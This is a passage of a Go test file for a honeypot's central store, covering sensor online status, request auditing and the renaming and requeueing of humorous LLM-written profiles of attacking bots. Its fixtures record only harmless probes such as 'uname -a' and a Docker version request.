	if !freshDossier.Online || freshDossier.OS != "ArcaOS 5.1.2" || len(freshDossier.Live) != 1 {
		t.Fatalf("expected online 0-session dossier for arcaos, got %+v", freshDossier)
	}
}

func TestTouchSensorFromSession(t *testing.T) {
	ctx := t.Context()
	st, err := Open(ctx, "")
	if err != nil {
		t.Fatalf("open master store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	now := time.Now().UTC().Truncate(time.Second)
	// Passive session touch merges SSH + Telnet ports for legacy sensors and ignores old backfills.
	if err := st.TouchSensorFromSession(ctx, &ingest.SessionBundle{
		Sensor: "legacy-1", Env: "openwrt", Hostname: "OpenWrt", OS: "OpenWrt 24.10", Arch: "mips",
		AuthMethod: "password", LocalAddr: "10.0.0.9:22", StartTime: now.Add(-time.Minute), EndTime: now,
	}, "198.51.100.90", now); err != nil {
		t.Fatalf("touch ssh: %v", err)
	}
	if err := st.TouchSensorFromSession(ctx, &ingest.SessionBundle{
		Sensor: "legacy-1", Env: "openwrt", Hostname: "OpenWrt", OS: "OpenWrt 24.10", Arch: "mips",
		AuthMethod: "telnet", LocalAddr: "10.0.0.9:23", StartTime: now.Add(-30 * time.Second), EndTime: now,
	}, "198.51.100.90", now); err != nil {
		t.Fatalf("touch telnet: %v", err)
	}
	if err := st.TouchSensorFromSession(ctx, &ingest.SessionBundle{
		Sensor: "legacy-old", Env: "fedora", Hostname: "fedora-srv-01", OS: "Fedora 42", Arch: "amd64",
		AuthMethod: "password", LocalAddr: "10.0.0.8:22", StartTime: now.Add(-time.Hour), EndTime: now.Add(-time.Hour),
	}, "198.51.100.91", now); err != nil {
		t.Fatalf("touch stale backfill: %v", err)
	}

	owrt, err := st.GetHoneypotStats(ctx, "", "OpenWrt", "openwrt")
	if err != nil {
		t.Fatalf("get openwrt dossier: %v", err)
	}
	if !owrt.Online || len(owrt.Live) != 1 || owrt.Live[0].SSHPort != 22 || owrt.Live[0].TelnetPort != 23 || owrt.Live[0].PublicHost != "198.51.100.90" {
		t.Fatalf("expected merged passive SSH+Telnet endpoint, got %+v", owrt.Live)
	}
	fed, err := st.GetHoneypotStats(ctx, "", "fedora-srv-01", "fedora")
	if err != nil {
		t.Fatalf("get fedora dossier: %v", err)
	}
	if fed.Online {
		t.Fatalf("stale session backfill should not mark fedora online: %+v", fed)
	}
}

func TestTouchSensorFromRequests(t *testing.T) {
	ctx := t.Context()
	st, err := Open(ctx, "")
	if err != nil {
		t.Fatalf("open master store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	now := time.Now().UTC().Truncate(time.Second)

	// Fresh HTTP request batch marks an HTTP-only sensor online on /hosts and OnlineSensorCount.
	if err := st.TouchSensorFromRequests(ctx, &ingest.RequestBatch{
		Sensor: "dvr-node",
		Records: []ingest.RequestRecord{
			{
				LocalID: 1, TS: now.Add(-time.Minute), Protocol: "http",
				Env: "hisilicon-dvr", Hostname: "hi3520d", OS: "HiLinux (HiSilicon Hi3520D ARMv7 DVR)", Arch: "arm",
			},
		},
	}, "198.51.100.77", now); err != nil {
		t.Fatalf("touch fresh requests: %v", err)
	}

	// Stale backfill (> OnlineWindow) must not mark a sensor online.
	if err := st.TouchSensorFromRequests(ctx, &ingest.RequestBatch{
		Sensor: "stale-dvr",
		Records: []ingest.RequestRecord{
			{
				LocalID: 1, TS: now.Add(-2 * time.Hour), Protocol: "http",
				Env: "netlink-gpon", Hostname: "netlink-ont", OS: "NetLink GPON", Arch: "mips",
			},
		},
	}, "198.51.100.78", now); err != nil {
		t.Fatalf("touch stale requests: %v", err)
	}

	// Explicit checkin for a rotated persona must not be overwritten by a delayed request batch for an older persona.
	if err := st.RecordCheckin(ctx, &ingest.Checkin{
		Sensor: "rotated-node", Env: "freebsd-amd64", Hostname: "bilbo", OS: "FreeBSD 15.1", Arch: "amd64",
		PublicHost: "198.51.100.79", SSHPort: 22,
	}, now); err != nil {
		t.Fatalf("record explicit checkin: %v", err)
	}
	if err := st.TouchSensorFromRequests(ctx, &ingest.RequestBatch{
		Sensor: "rotated-node",
		Records: []ingest.RequestRecord{
			{
				LocalID: 2, TS: now.Add(-30 * time.Second), Protocol: "http",
				Env: "hisilicon-dvr", Hostname: "hi3520d", OS: "HiLinux", Arch: "arm",
			},
		},
	}, "198.51.100.79", now); err != nil {
		t.Fatalf("touch rotated requests: %v", err)
	}

	if got := st.OnlineSensorCount(ctx); got != 2 {
		t.Fatalf("OnlineSensorCount = %d, want 2 (dvr-node + rotated-node)", got)
	}
	hosts, err := st.ListHoneypots(ctx)
	if err != nil {
		t.Fatalf("ListHoneypots: %v", err)
	}
	onlineByHost := make(map[string]bool, len(hosts))
	for _, h := range hosts {
		onlineByHost[h.Hostname] = h.Online
	}
	if !onlineByHost["hi3520d"] {
		t.Errorf("expected hi3520d to be online, got %+v", onlineByHost)
	}
	if !onlineByHost["bilbo"] {
		t.Errorf("expected rotated explicit checkin bilbo to stay online, got %+v", onlineByHost)
	}
	if onlineByHost["netlink-ont"] {
		t.Errorf("stale request backfill netlink-ont should not be online: %+v", onlineByHost)
	}
}

func TestIngestAndAuditRequestRecordsNilBody(t *testing.T) {
	ctx := t.Context()
	st, err := Open(ctx, "")
	if err != nil {
		t.Fatalf("open master store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	now := time.Now().UTC().Truncate(time.Second)
	// Nil Body mimics unmarshaling a shipped RequestBatch where empty body was omitted via omitempty.
	batch := &ingest.RequestBatch{
		Sensor: "sensor-req-1",
		Records: []ingest.RequestRecord{
			{
				LocalID: 1, TS: now.Add(-2 * time.Minute), Protocol: "http", Env: "ubuntu-amd64",
				Hostname: "ml-node-01", RemoteAddr: "198.51.100.30:40000", RemoteIP: "198.51.100.30",
				Port: 8080, Method: "GET", Target: "/geoserver/wfs", Body: nil, BodyComplete: true,
				Status: 200, Disposition: "responded",
			},
			{
				LocalID: 2, TS: now.Add(-time.Minute), Protocol: "docker", Env: "ubuntu-amd64",
				Hostname: "ml-node-01", RemoteAddr: "198.51.100.31:40001", RemoteIP: "198.51.100.31",
				Port: 2375, Method: "GET", Target: "/version", Body: nil, BodyComplete: true,
				Status: 200, Disposition: "responded",
			},
		},
	}
	if err := st.IngestRequestBatch(ctx, batch); err != nil {
		t.Fatalf("IngestRequestBatch: %v", err)
	}

	allRep, err := st.AuditRequests(ctx, RequestAuditFilter{
		Since: now.Add(-time.Hour), Until: now.Add(time.Minute), Method: "GET",
	})
	if err != nil {
		t.Fatalf("AuditRequests(GET): %v", err)
	}
	if allRep.Total != 2 || len(allRep.Requests) != 2 {
		t.Fatalf("expected 2 GET request records, got total=%d len=%d", allRep.Total, len(allRep.Requests))
	}

	dockerRep, err := st.AuditRequests(ctx, RequestAuditFilter{
		Since: now.Add(-time.Hour), Until: now.Add(time.Minute), Protocol: "docker",
	})
	if err != nil {
		t.Fatalf("AuditRequests(docker): %v", err)
	}
	if dockerRep.Total != 1 || len(dockerRep.Requests) != 1 || dockerRep.Requests[0].Target != "/version" {
		t.Fatalf("expected 1 docker /version record, got %+v", dockerRep)
	}
}

func TestRenamePersonality(t *testing.T) {
	ctx := t.Context()
	st, err := Open(ctx, "")
	if err != nil {
		t.Fatalf("open master store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	now := time.Now().UTC().Truncate(time.Second)
	sessID, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:     "sensor-1",
		SID:        "ren-1",
		Env:        "solaris11",
		Hostname:   "sparky-t4",
		OS:         "Oracle Solaris 11.2",
		Arch:       "sparc64",
		User:       "root",
		AuthMethod: "password",
		RemoteIP:   "203.0.113.7",
		StartTime:  now,
		EndTime:    now.Add(time.Second),
		Events:     []ingest.Event{{TS: now, Kind: "cmd", Input: "uname -a", Output: "SunOS\n"}},
	})
	if err != nil {
		t.Fatalf("ingest session: %v", err)
	}
	sess, err := st.GetSession(ctx, sessID)
	if err != nil {
		t.Fatalf("get session: %v", err)
	}
	hash := sess.PersonalityHash

	if err := st.SaveRoast(ctx, &Personality{
		Hash:          hash,
		Name:          "The Kernel Inspector",
		LatinName:     "Unameus curiousus",
		Archetype:     "Recon Scout",
		Roast:         "Checks uname and leaves.",
		DignityScore:  "4/10",
		SignatureMove: "uname -a",
		LLMOSCount:    1,
	}); err != nil {
		t.Fatalf("save roast: %v", err)
	}
	if err := st.SaveEnvRoast(ctx, hash, "solaris11", "The Kernel Inspector meets Solaris 11", "Expected Linux, found SPARC."); err != nil {
		t.Fatalf("save env roast: %v", err)
	}

	// Rename updates personality name, keeps llm_status='done', rewrites the encounter title prefix, and requeues the env roast.
	oldName, err := st.RenamePersonality(ctx, hash, "Captain Uname")
	if err != nil {
		t.Fatalf("RenamePersonality: %v", err)
	}
	if oldName != "The Kernel Inspector" {
		t.Fatalf("oldName = %q, want %q", oldName, "The Kernel Inspector")
	}
	got, err := st.GetPersonality(ctx, hash)
	if err != nil {
		t.Fatalf("get personality: %v", err)
	}
	if got.Name != "Captain Uname" || got.LLMStatus != "done" || got.LatinName != "Unameus curiousus" {
		t.Fatalf("unexpected personality after rename: %+v", got)
	}
	updatedSess, err := st.GetSession(ctx, sessID)
	if err != nil {
		t.Fatalf("get updated session: %v", err)
	}
	if updatedSess.PersonalityName != "Captain Uname" || updatedSess.SessionTitle != "Captain Uname meets Solaris 11" {
		t.Fatalf("unexpected session after rename: name=%q title=%q", updatedSess.PersonalityName, updatedSess.SessionTitle)
	}
	pendingEnv, err := st.ListPendingEnvRoastsSettled(ctx, 10, 0)
	if err != nil {
		t.Fatalf("list pending env roasts: %v", err)
	}
	if len(pendingEnv) != 1 || pendingEnv[0].PersonalityHash != hash || pendingEnv[0].PersonalityName != "Captain Uname" {
		t.Fatalf("expected renamed species env roast to be pending, got %+v", pendingEnv)
	}

	// Zero-command static personality retains llm_status='static' on rename.
	staticSessID, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:        "sensor-1",
		SID:           "ren-static",
		Env:           "solaris11",
		Hostname:      "sparky-t4",
		OS:            "Oracle Solaris 11.2",
		Arch:          "sparc64",
		User:          "root",
		AuthMethod:    "password",
		ClientVersion: "SSH-2.0-Scanner",
		RemoteIP:      "203.0.113.8",
		StartTime:     now,
		EndTime:       now.Add(time.Second),
	})
	if err != nil {
		t.Fatalf("ingest static session: %v", err)
	}
	staticSess, err := st.GetSession(ctx, staticSessID)
	if err != nil {
		t.Fatalf("get static session: %v", err)
	}
	if _, err := st.RenamePersonality(ctx, staticSess.PersonalityHash, "Silent Knocker"); err != nil {
		t.Fatalf("rename static personality: %v", err)
	}
	staticBot, err := st.GetPersonality(ctx, staticSess.PersonalityHash)
	if err != nil {
		t.Fatalf("get static personality: %v", err)
	}
	if staticBot.Name != "Silent Knocker" || staticBot.LLMStatus != "static" {
		t.Fatalf("expected static personality to keep llm_status=static, got %+v", staticBot)
	}

	// Unknown hash returns sql.ErrNoRows.
	if _, err := st.RenamePersonality(ctx, "deadbeef0000", "Nobody"); !errors.Is(err, sql.ErrNoRows) {
		t.Fatalf("expected sql.ErrNoRows for unknown hash, got %v", err)
	}
}

func TestRequeueRoastUsesMostRecentSessionAndHint(t *testing.T) {
	ctx := t.Context()
	st, err := Open(ctx, "")
	if err != nil {
		t.Fatalf("open master store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	now := time.Now().UTC().Truncate(time.Second)
	// Older session with higher comedy score (password crime + error) becomes BestSessionID.
	olderID, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:        "sensor-1",
		SID:           "older-high-score",
		Env:           "solaris11",
		Hostname:      "sparky-t4",
		OS:            "Oracle Solaris 11.2",
		Arch:          "sparc64",
		User:          "root",
		AuthMethod:    "password",
		Password:      "123456",
		ClientVersion: "SSH-2.0-OldClient",
		RemoteIP:      "203.0.113.10",
		StartTime:     now.Add(-2 * time.Hour),
		EndTime:       now.Add(-2*time.Hour + 5*time.Second),
		Events:        []ingest.Event{{TS: now.Add(-2 * time.Hour), Kind: "cmd", Input: "uname -a", Output: "command not found\n", ExitCode: 127}},
	})
	if err != nil {
		t.Fatalf("ingest older session: %v", err)
	}
	// Newer session with lower comedy score should be picked by RequeueRoast.
	newerID, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:        "sensor-1",
		SID:           "newer-recent",
		Env:           "freebsd-amd64",
		Hostname:      "beastie-01",
		OS:            "FreeBSD 15.1",
		Arch:          "amd64",
		User:          "admin",
		AuthMethod:    "password",
		Password:      "artisanal-pass-99",
		ClientVersion: "SSH-2.0-NewClient",
		RemoteIP:      "203.0.113.11",
		StartTime:     now.Add(-10 * time.Second),
		EndTime:       now,
		Events:        []ingest.Event{{TS: now, Kind: "cmd", Input: "uname -a", Output: "FreeBSD\n", ExitCode: 0}},
	})
	if err != nil {
		t.Fatalf("ingest newer session: %v", err)
	}

	olderSess, err := st.GetSession(ctx, olderID)
	if err != nil {
		t.Fatalf("get older session: %v", err)
	}
	hash := olderSess.PersonalityHash
	if err := st.SaveRoast(ctx, &Personality{Hash: hash, Name: "Old Bot Name", Roast: "Old roast.", LLMOSCount: 2}); err != nil {
		t.Fatalf("save roast: %v", err)
	}
	if err := st.SaveEnvRoast(ctx, hash, "solaris11", "Old Bot Name meets Solaris 11", "Old env roast."); err != nil {
		t.Fatalf("save env roast: %v", err)
	}

	gotSessionID, err := st.RequeueRoast(ctx, hash, "focus on uname flags", "")
	if err != nil {
		t.Fatalf("RequeueRoast: %v", err)
	}
	if gotSessionID != newerID {
		t.Fatalf("RequeueRoast picked session %q, want latest %q (older=%q)", gotSessionID, newerID, olderID)
	}

	p, err := st.GetPersonality(ctx, hash)
	if err != nil {
		t.Fatalf("get personality: %v", err)
	}
	if p.LLMStatus != "pending" || p.LLMHint != "focus on uname flags" || p.LLMSessionID != newerID || p.Name != "Old Bot Name" {
		t.Fatalf("unexpected requeued personality: %+v", p)
	}

	// Explicit requeue bypasses settleDelay so regeneration can start immediately.
	pending, err := st.ListPendingRoastsSettled(ctx, 10, 2*time.Minute)
	if err != nil {
		t.Fatalf("list pending settled: %v", err)
	}
	if len(pending) != 1 || pending[0].Hash != hash || pending[0].LLMSessionID != newerID || pending[0].LLMHint != "focus on uname flags" {
		t.Fatalf("expected requeued personality immediately ready, got %+v", pending)
	}

	// Saving the new roast clears llm_hint and llm_session_id and frees env roasts to regenerate.
	if err := st.SaveRoast(ctx, &Personality{Hash: hash, Name: "Uname Flag Specialist", Roast: "New roast.", LLMOSCount: 2}); err != nil {
		t.Fatalf("save regenerated roast: %v", err)
	}
	after, err := st.GetPersonality(ctx, hash)
	if err != nil {
		t.Fatalf("get personality after save: %v", err)
	}
	if after.LLMHint != "" || after.LLMSessionID != "" || after.LLMStatus != "done" {
		t.Fatalf("expected hint and session override cleared after SaveRoast, got %+v", after)
	}
	envPending, err := st.ListPendingEnvRoastsSettled(ctx, 10, 0)
	if err != nil {
		t.Fatalf("list pending env roasts: %v", err)
	}
	if len(envPending) == 0 {
		t.Fatalf("expected encounter roasts to be requeued after RequeueRoast")
	}

	// Unknown bot and mismatched session ID return expected errors.
	if _, err := st.RequeueRoast(ctx, "deadbeef0000", "hint", ""); !errors.Is(err, sql.ErrNoRows) {
		t.Fatalf("expected sql.ErrNoRows for unknown hash, got %v", err)
	}
	if _, err := st.RequeueRoast(ctx, hash, "hint", "nonexistent-session"); !errors.Is(err, ErrSessionNotFound) {
		t.Fatalf("expected ErrSessionNotFound for bad session_id, got %v", err)
	}
}
